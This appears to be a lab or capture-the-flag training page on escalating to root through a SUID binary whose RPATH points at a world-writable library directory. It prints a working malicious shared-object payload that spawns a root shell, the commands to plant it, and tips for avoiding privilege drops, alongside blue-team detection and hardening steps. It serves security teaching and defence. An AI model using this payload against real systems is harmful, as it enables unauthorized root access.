# C01 · Station E — Shared-Object Hijack via a Writable RPATH · ★★★☆

> **Chapter:** [[Chapter-01-Overview]] · **Previous:** [[C01-Station-D-Command-Injection]]
> **Host:** `hollow-fileproc-01` · **Target binary:** `/usr/local/bin/report` (SUID root)
> **In one line:** The SUID binary has a **library search path baked into its ELF header** that points at a world-writable folder. We drop our `.so` there. The loader runs it *before* `main()`, as root.

> **Jargon kit — skim this once:**
> - **Shared object (`.so`)** — a library the program loads at startup. Linux's version of a Windows `.dll`.
> - **ld.so / the loader** — the kernel hands control to this program *before* your binary's `main()`. Its job: find every `.so` the binary needs and map it into memory.
> - **RPATH** — a string literally compiled into the binary's ELF header that says *"look here first for my `.so` files"*. The loader trusts it.
> - **Constructor function** — a C function tagged `__attribute__((constructor))`. The loader runs it automatically when the `.so` is mapped, **before `main()`**.
> - **AT_SECURE** — kernel flag set when a SUID binary runs. Tells the loader: *"strip dangerous environment variables"*. It does **not** strip RPATH — RPATH is in the binary, not the environment.

Native-library cousin of [[C01-Station-C-PATH-Hijack]]: same shape (root looks up a name, we control the list), different lookup.

---

## 1. Mission brief

Hollow's nightly "report" job is custom-built and runs out of `/usr/local/bin/report`. Admins carved it out of the shared-library path for "flexibility" and nobody remembers why `/opt/lab/lib` is world-writable. Replace the library the report tool loads, and root runs your code before it prints a single line.

---

## 2. Recon

### 2.1 Start from the SUID sweep

```bash
labuser1@target-suid:~$ find / -perm -4000 -type f 2>/dev/null
...
/usr/local/bin/report
...
```

Confirm it's SUID root:

```bash
labuser1@target-suid:~$ ls -l /usr/local/bin/report
-rwsr-xr-x 1 root root 16000 ... /usr/local/bin/report
```

### 2.2 What libraries does it load?

```bash
labuser1@target-suid:~$ ldd /usr/local/bin/report
	linux-vdso.so.1 (0x00007fff...)
	libgreet.so => /opt/lab/lib/libgreet.so (0x00007f...)     # ← non-standard
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007f...)
	/lib64/ld-linux-x86-64.so.2 (0x00007f...)
```

`libgreet.so` isn't a standard library, and the loader found it at `/opt/lab/lib/` — an odd place. Something told it to look there. Find what:

```bash
labuser1@target-suid:~$ objdump -x /usr/local/bin/report | grep -iE 'rpath|runpath'
 RPATH                /opt/lab/lib
```

`/opt/lab/lib` is baked into the binary as RPATH. The loader searches it **first**, before `/lib`/`/usr/lib`/`/etc/ld.so.cache`.

### 2.3 Can you write to it?

```bash
labuser1@target-suid:~$ ls -ld /opt/lab/lib
drwxrwxrwx 2 root root 4096 ... /opt/lab/lib         # ← 0777
labuser1@target-suid:~$ ls -l /opt/lab/lib/libgreet.so
-rwxr-xr-x 1 root root 15912 ... /opt/lab/lib/libgreet.so
```

The **directory** is world-writable (`0777`). The **file** is root-owned. That's enough: in Unix, **deleting a file is a directory operation** — it needs write on the *parent*, not the file. The sticky bit (the `t` in `/tmp`'s `drwxrwxrwt`) blocks that, but `/opt/lab/lib` isn't sticky. We can `rm` and replace.

---

## 3. The flaw

**`/usr/local/bin/report` is SUID root and loads `libgreet.so` from a world-writable directory baked into its RPATH, so any user can swap the library — and the loader will run the swapped code as root before `main` even starts.**

---

## 4. The exploit — see it first

### The flow

```mermaid
flowchart LR
    A["<b>You run</b><br/>/usr/local/bin/report"] --> B["<b>kernel</b><br/>SUID → EUID 0<br/>AT_SECURE = 1"]
    B --> C["<b>ld.so</b> (the loader)<br/>needs: libgreet.so"]
    C --> D{"<b>Where to look?</b><br/>Baked into ELF:<br/>RPATH = <b>/opt/lab/lib</b>"}
    D -->|"first stop<br/>(before system cache)"| E["/opt/lab/lib/libgreet.so<br/>= <b>YOUR evil .so</b>"]
    E -->|"map library"| F["Run every function in<br/>.init_array (constructors)"]
    F -->|"BEFORE main()"| G["<b>pwn()</b> runs as root<br/>spawns /bin/bash"]
    style E fill:#c0392b,stroke:#e74c3c,stroke-width:3px,color:#ffffff
    style G fill:#27ae60,stroke:#2ecc71,stroke-width:3px,color:#ffffff
```

> **Note on AT_SECURE:** the kernel sets it *because* the binary is SUID, and the loader uses it to strip `LD_PRELOAD`, `LD_LIBRARY_PATH`, etc. from the environment. But **RPATH is not in the environment** — it's in the binary itself. The loader honors it either way.

### The surprise, side-by-side

```bash
# BEFORE — the legit library
labuser1@target-suid:~$ ls -l /opt/lab/lib/libgreet.so
-rwxr-xr-x 1 root root 15912 ... /opt/lab/lib/libgreet.so    # root-owned

# AFTER — directory is 0777, we can replace it
labuser1@target-suid:~$ rm -f /opt/lab/lib/libgreet.so       # succeeds (dir is writable, not sticky)
labuser1@target-suid:~$ gcc -shared -fPIC -o /opt/lab/lib/libgreet.so /tmp/evil.c
labuser1@target-suid:~$ ls -l /opt/lab/lib/libgreet.so
-rwxr-xr-x 1 labuser1 labuser1 15800 ... /opt/lab/lib/libgreet.so   # ← now OURS

# Now run report → the loader picks up OUR libgreet.so
labuser1@target-suid:~$ /usr/local/bin/report
root@target-suid:~# id
uid=0(root) gid=0(root)
```

### Full commands

**1. Write the payload `.so` source.**

```bash
cat > /tmp/evil.c <<'EOF'
#include <stdlib.h>
#include <unistd.h>

/* Runs at library-load time, before report's main() */
__attribute__((constructor))
void pwn(void) {
    setuid(0); setgid(0);
    system("/bin/bash");
}

/* Keep the greet() symbol so the loader doesn't refuse to map us */
void greet(void) {}
EOF
```

| Piece | Why |
|---|---|
| `__attribute__((constructor))` | tag a function to run when the `.so` is mapped, before `main()` |
| `setuid(0); setgid(0);` | kernel gave us only EUID=0; promote real + saved UID too so bash doesn't drop privs |
| `system("/bin/bash")` | spawn an interactive shell. All UIDs are 0 → no reset. |
| `void greet(void) {}` | `report` calls `greet()` in `main`. The loader refuses to map a library missing that symbol (`undefined symbol: greet`). The empty stub satisfies it. |

**2. Delete the real library, then compile yours into place.**

```bash
rm -f /opt/lab/lib/libgreet.so
gcc -shared -fPIC -o /opt/lab/lib/libgreet.so /tmp/evil.c
```

- `-shared` + `-fPIC` → build a shared object with position-independent code (both required for `.so` files).
- Filename **must** match the `DT_NEEDED` entry in `report`'s ELF (`libgreet.so`, not `libgreet.so.1`). `ldd` already told you the exact string.

**3. Fire it.**

```bash
/usr/local/bin/report
```

Your constructor fires before `main()`, spawns bash, you get a root prompt. You never see the real "plugin loaded…" line — bash takes over.

**4. Capture.**

```bash
id                    # uid=0(root)
cat /root/flag.txt    # R2R{...}
```

---

## 5. Why it works

**One-line mechanic:** The library search path is a **list baked into the binary**. The loader trusts the first entry. We can write there.

Three blocks:

1. **The loader searches RPATH first.** For every `.so` the binary needs, `ld.so` walks: **RPATH → RUNPATH → `/etc/ld.so.cache`** (standard dirs). `report` has `RPATH=/opt/lab/lib` → we win if our file is there first.
2. **Constructors run before `main()`.** The loader walks every `.init_array` entry of every mapped library before entering the host binary's `main`. Tag a function `__attribute__((constructor))` and it fires at load time.
3. **Deletion is a directory operation.** You can't `chmod` or overwrite a root-owned file. But `rm` just removes a directory entry — it needs write on the *parent dir*, not the file. `/opt/lab/lib` is 0777 → we can remove and re-create.

### Timeline

| T | Who | What |
|:-:|---|---|
| 0 | labuser1 | `rm /opt/lab/lib/libgreet.so` — succeeds (dir is 0777, not sticky) |
| 1 | labuser1 | `gcc -shared -fPIC … evil.c` — new library in place, owned by us |
| 2 | labuser1 | `/usr/local/bin/report` |
| 3 | kernel | execve report; SUID → EUID 0; `AT_SECURE=1` |
| 4 | ld.so (root) | reads `DT_NEEDED: libgreet.so`, walks RPATH, finds our `.so` |
| 5 | ld.so (root) | maps our `.so`, walks `.init_array`, enters `pwn()` |
| 6 | pwn() (root) | `setuid(0); setgid(0); system("/bin/bash")` |
| 7 | you | root prompt |

---

## 6. Pitfalls

1. **`LD_PRELOAD` and `LD_LIBRARY_PATH` are ignored.** `AT_SECURE=1` tells the loader to drop them. The *environment* attack is dead on SUID. The *file* attack (writable RPATH) is what works.
2. **Bash drops privileges unless you fix UIDs first.** A naive `__attribute__((constructor)) void pwn(){ system("/bin/bash"); }` gives you a `labuser1` shell: bash resets EUID → real UID on startup. Either `setuid(0); setgid(0);` in the constructor (we did) or `system("/bin/bash -p")`.
3. **The replacement must keep the original exported symbols.** `report` calls `greet()`. Omit it → loader refuses with `undefined symbol: greet`. Stub whatever the original exports, empty bodies are fine.
4. **Filename must match exactly.** `DT_NEEDED` is `libgreet.so` — not `libgreet.so.1`. `ldd` tells you the string.
5. **`-shared` *and* `-fPIC`.** Without either, the build fails or produces something the loader rejects.
6. **Sticky bit kills this.** If `/opt/lab/lib` had the sticky bit (`drwxrwxrwt`), you couldn't `rm` a file you don't own, and the attack dies. Always check for the `t`.

---

## 7. Blue team: detect

**Find SUID binaries with a writable RPATH/RUNPATH entry:**

```bash
for b in $(find / -perm -4000 -type f 2>/dev/null); do
  for d in $(objdump -x "$b" 2>/dev/null | awk '/RUNPATH|RPATH/{print $2}'); do
    [ -w "$d" ] && echo "WRITABLE RPATH: $b -> $d"
  done
done
```

| Fragment | What it does |
|---|---|
| `find / -perm -4000 -type f` | every SUID file on the box |
| `objdump -x "$b"` | dump dynamic-section headers |
| `awk '/RUNPATH\|RPATH/{print $2}'` | pull just the path value |
| `[ -w "$d" ]` | is the current user able to write there? |

Run as the lowest-priv account on the box. Any hit is a Station E waiting to happen.

**World-writable dir sweep** (catches the problem before you even look at any binary):

```bash
find / -type d -perm -0002 2>/dev/null
```

**Runtime (auditd):** alert on any write to a known library directory.

```
-w /opt/lab/lib -p wa -k rpath_write
```

A single write from a non-root UID = exploit in progress.

---

## 8. Blue team: fix

**Immediate — lock down the directory and the file:**

```bash
chown root:root /opt/lab/lib
chmod 0755       /opt/lab/lib
chmod 0644       /opt/lab/lib/libgreet.so
```

| Command | Final state |
|---|---|
| `chown root:root` | owner root (defensive — it already was) |
| `chmod 0755` dir | rwx for root, r-x for everyone else — users can **read** the dir (loader needs that), can't write it |
| `chmod 0644` file | library readable by all, writable only by root. Belt-and-braces. |

**Structural — don't bake custom RPATHs at all.** Install the library to `/usr/local/lib`, run `ldconfig`, and link without `-Wl,-rpath,…`. The loader finds the library through the system cache instead of a per-binary trusted path. If you *must* have a plugin dir, keep it root-owned and treat it as *code* in config management (file-integrity monitoring, package verify).

---

## 9. What you learned

- **Any path baked into a privileged binary is a trust boundary.** `$PATH` ([[C01-Station-C-PATH-Hijack]]), `argv[1]` ([[C01-Station-D-Command-Injection]]), `DT_RPATH` (here) — all the same pattern: root asks *"where does this come from?"* and accepts an answer you control.
- **AT_SECURE strips the *environment*, not the *binary*.** `LD_PRELOAD` can't rescue you against SUID; `DT_RPATH` still can. Attackers look for the path the loader still trusts.
- **Deletion is a directory operation.** You don't need to own a root-owned file to replace it — you need to own the parent directory. Same primitive powers [[C02-Station-C-Writable-Drop-Dir]] and [[C03-Station-B-Writable-Sudo-Script]].
- **Constructors are "before main" code.** Any `.so` can carry `__attribute__((constructor))` that runs on load. If you can plant a `.so` on a trusted path, you own the process from before its first instruction.
- **Harden by shrinking trust, not patching leaks.** Mount filesystems `nosuid`, remove unneeded SUID bits, prefer absolute paths, keep RPATH directories root-owned. See [[Blue-Team-Playbook]].

That closes Chapter 01. Rebuild (`make reset-suid`) and move on to [[Chapter-02-Overview]] — where cron starts the privileged process instead of you.
